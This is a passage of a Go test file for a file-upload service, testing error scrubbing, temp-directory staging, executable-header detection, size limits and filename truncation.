		http.StatusBadRequest:          httptest.NewRequest(http.MethodPost, "/upload", strings.NewReader("not multipart")),
	} {
		req.Header.Set("Content-Type", ct)
		rec := httptest.NewRecorder()
		Config{Storage: brokenStorage{err: boom}}.handleUpload(rec, req)
		if rec.Code != want || strings.Contains(rec.Body.String(), "disk gone") {
			t.Errorf("upload = %d %q, want %d", rec.Code, rec.Body.String(), want)
		}
	}
}

func TestLocalStorageStagesSavesInTheConfiguredTempDir(t *testing.T) {
	base, outside := t.TempDir(), t.TempDir()
	inside := filepath.Join(base, "staging")
	if err := os.Mkdir(inside, 0o700); err != nil {
		t.Fatal(err)
	}
	for key, tempDir := range map[string]string{"in.txt": inside, "sub/out.txt": outside} {
		store := NewLocalStorage(base, WithTempDir(tempDir), WithPermissions(0o640))
		mustSave(t, store, key, "staged "+key)
		if got := readKey(t, store, key); got != "staged "+key {
			t.Errorf("object %q = %q", key, got)
		}
		if left, err := os.ReadDir(tempDir); err != nil || len(left) != 0 {
			t.Errorf("staging dir %s still holds %v (err %v)", tempDir, left, err)
		}
		if err := store.Close(); err != nil {
			t.Errorf("close: %v", err)
		}
	}
	store := newTestLocalStorage(t, base)
	store.tempDir = filepath.Join(outside, "absent")
	err := store.Save(context.Background(), "lost.txt", strings.NewReader("x"))
	if err == nil || !strings.Contains(err.Error(), "storage: create temp file") || strings.Contains(err.Error(), outside) {
		t.Fatalf("Save with a missing temp dir = %v, want a scrubbed create-temp error", err)
	}
	if ok, err := store.Exists(context.Background(), "lost.txt"); ok || err != nil {
		t.Fatalf("failed save left an object: %v, %v", ok, err)
	}
}

func TestUploadPureHelpers(t *testing.T) {
	if got := ScrubPath("open /srv/up/a.txt: denied under /srv/up", "/srv/up", "/srv/up/a.txt"); got != "open <file>: denied under <base>" {
		t.Errorf("ScrubPath = %q", got)
	}
	if got := ScrubPath("open /srv/up", "", ""); got != "open /srv/up" {
		t.Errorf("ScrubPath with nothing to scrub = %q", got)
	}
	for head, want := range map[string]bool{
		"MZ\x90": true, "\x7fELF\x02": true, "\xca\xfe\xba\xbe": true, "\xcf\xfa\xed\xfe": true,
		"\x7fEL": false, "PK\x03\x04": false, "": false,
	} {
		if got := isExecutableMagic([]byte(head)); got != want {
			t.Errorf("isExecutableMagic(%q) = %v, want %v", head, got, want)
		}
	}
	for _, tc := range []struct {
		size, max int64
		refused   bool
	}{{1 << 40, 0, false}, {5, -1, false}, {5, 5, false}, {6, 5, true}} {
		if err := ValidateSize(tc.size, tc.max); (err != nil) != tc.refused {
			t.Errorf("ValidateSize(%d, %d) = %v", tc.size, tc.max, err)
		}
	}
	longExt := "a." + strings.Repeat("x", MaxFilenameBytes)
	if got := capFilenameBytes(longExt); got != longExt[:MaxFilenameBytes] {
		t.Errorf("capFilenameBytes with an over-long extension kept %d bytes", len(got))
	}
	if truncateRunes("abc", 0) != "" || truncateRunes("h\u00e9llo", 2) != "h" {
		t.Errorf("truncateRunes: zero budget %q, mid-rune cut %q", truncateRunes("abc", 0), truncateRunes("h\u00e9llo", 2))
	}
}
